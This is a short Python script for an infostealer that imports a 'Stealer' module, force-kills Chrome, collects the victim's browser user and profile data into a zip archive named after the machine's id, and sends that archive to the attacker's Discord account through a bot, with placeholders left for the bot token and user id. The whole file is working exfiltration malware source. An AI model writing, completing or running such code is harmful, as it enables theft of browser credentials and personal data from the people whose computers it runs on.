import discord

import tempfile
import shutil
import uuid
import os

from Stealer import UserManager

BOT_TOKEN: str = "<BOT TOKEN>"
USER_ID: int = "<YOUR USER ID (int)>"

""" bot = commands.Bot(command_prefix="!", intents=discord.Intents.all())

@bot.event
async def on_ready():
    user = await bot.fetch_user(USER_ID)
    await user.send("ciao") """

client = discord.Client(intents=discord.Intents.default())

@client.event
async def on_ready():
    print("Creating temp directory...")
    with tempfile.TemporaryDirectory() as temp_path:
        try:
            os.system("taskkill /f /im chrome.exe")
        except:
            pass

        path = os.path.join(temp_path, f"PC {uuid.getnode()}")
        
        user_manager = UserManager.get()
        user_manager.save(path)

        caption = "\n".join([f"**{user.user_name}** ({len(user.profiles)} profiles):\n{"\n".join([f". {profile.name} ({profile.profile_name})" for profile in user.profiles])}" for user in user_manager.users])

        print("Making archive...")
        zip_path = shutil.make_archive(path, "zip", path)

        print("Sending archive...")
        user = await client.fetch_user(USER_ID)
        await user.send(caption, file=discord.File(zip_path))

        await client.close()

client.run(BOT_TOKEN)
